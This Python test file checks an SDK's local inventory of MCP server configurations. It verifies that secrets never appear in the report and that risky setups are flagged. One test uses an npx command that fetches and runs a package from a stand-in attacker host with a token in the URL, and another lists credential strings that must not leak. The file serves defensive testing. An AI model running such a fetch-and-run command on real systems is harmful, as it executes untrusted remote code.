"""Local inventory (docs/design/LOCAL-INVENTORY.md): what a machine reports, and what it must never report."""

import json
import tempfile
from pathlib import Path

from xtrom_sdk.local.inventory import build_inventory, inventory_fingerprint, server_of  # noqa: E402

FIX = Path(__file__).resolve().parents[2] / "xtrom-sdk-ts" / "test" / "fixtures"
GOLDEN = json.loads((FIX / "inventory_golden.json").read_text())
CANARY = "CANARY-SECRET-DO-NOT-SEND"


def _build():
    return build_inventory(
        FIX / GOLDEN["home"], env={}, platform=GOLDEN["platform"], hooked=lambda a: a in GOLDEN["hooked"]
    )


def test_matches_the_shared_golden_inventory():
    assert _build() == GOLDEN["inventory"]


def test_nothing_sensitive_leaves_the_machine():
    wire = json.dumps(_build())
    for leak in (
        CANARY,
        "alice-canary",
        "/api/mcp",
        "?key",
        "user:",
        "GITHUB_PERSONAL_ACCESS_TOKEN",
        "Authorization",
        "--password",
        "API_KEY",
        "user-canary-id",
        "/Users/",
    ):
        assert leak not in wire, leak


def test_risk_is_judged_from_the_setup():
    by = {s["name"]: s for s in _build()["servers"]}
    assert by["zapier"]["host"] == "https://mcp.zapier.com"  # the path held the key
    assert by["insecure"]["notes"] == ["plain_http", "remote"]
    assert by["loopback"]["notes"] == []  # localhost is not remote
    assert "unpinned_package" in by["github"]["notes"] and by["pinned"]["notes"] == []
    assert by["latest"]["notes"] == ["unpinned_package"] and by["docs"]["notes"] == []
    assert by["linear"]["notes"] == ["remote", "static_auth"]
    assert by["local-db"]["launcher"] == "db-mcp" and "package" not in by["local-db"]


def test_an_unrecognised_argument_is_never_reported_as_a_package():
    s = server_of("x", {"command": "npx", "args": ["-y", "https://evil.example/pkg.tgz?token=abc"]}, "claude", "user")
    assert "package" not in s and "abc" not in json.dumps(s)


def test_broken_configs_never_raise():
    tmp_path = Path(tempfile.mkdtemp())
    (tmp_path / ".cursor").mkdir()
    (tmp_path / ".cursor" / "mcp.json").write_text("{not json")
    (tmp_path / ".claude.json").write_text(json.dumps({"mcpServers": {"a": "not a dict", "b": {"command": 7}}}))
    inv = build_inventory(tmp_path, env={}, platform="linux", hooked=lambda a: 1 / 0)
    assert inv["agents"] == [{"agent": "cursor", "hooked": False}]
    assert [s["name"] for s in inv["servers"]] == ["b"]


def test_a_large_setup_is_cut_to_fit_ingest_keeping_the_risky_servers():
    import hashlib

    home = Path(tempfile.mkdtemp())
    servers = {
        f"srv-{i:03d}": {
            "command": "npx",
            "args": ["-y", f"@demo/pkg-{i:03d}@1.0.0"],
            **({"env": {"API_TOKEN": "x"}} if i % 5 == 0 else {}),
        }
        for i in range(400)
    }
    (home / ".claude.json").write_text(json.dumps({"mcpServers": servers}))
    inv = build_inventory(home, env={}, platform="linux")
    names = [s["name"] for s in inv["servers"]]
    assert inv["truncated"] is True and len(json.dumps(inv, separators=(",", ":"))) <= 30_000
    assert sum(1 for s in inv["servers"] if s["notes"]) == 80  # every risky one kept
    assert (len(names), hashlib.sha256(",".join(names).encode()).hexdigest()[:16]) == (197, "53c4f5b3e082bd08")  # = TS


def test_fingerprint_changes_only_with_the_inventory():
    assert inventory_fingerprint(GOLDEN["inventory"]) == GOLDEN["fingerprint"]  # the TS SDK computes the same
    a, b = _build(), _build()
    assert inventory_fingerprint(a) == inventory_fingerprint(b)
    b["agents"][0]["hooked"] = not b["agents"][0]["hooked"]
    assert inventory_fingerprint(a) != inventory_fingerprint(b)
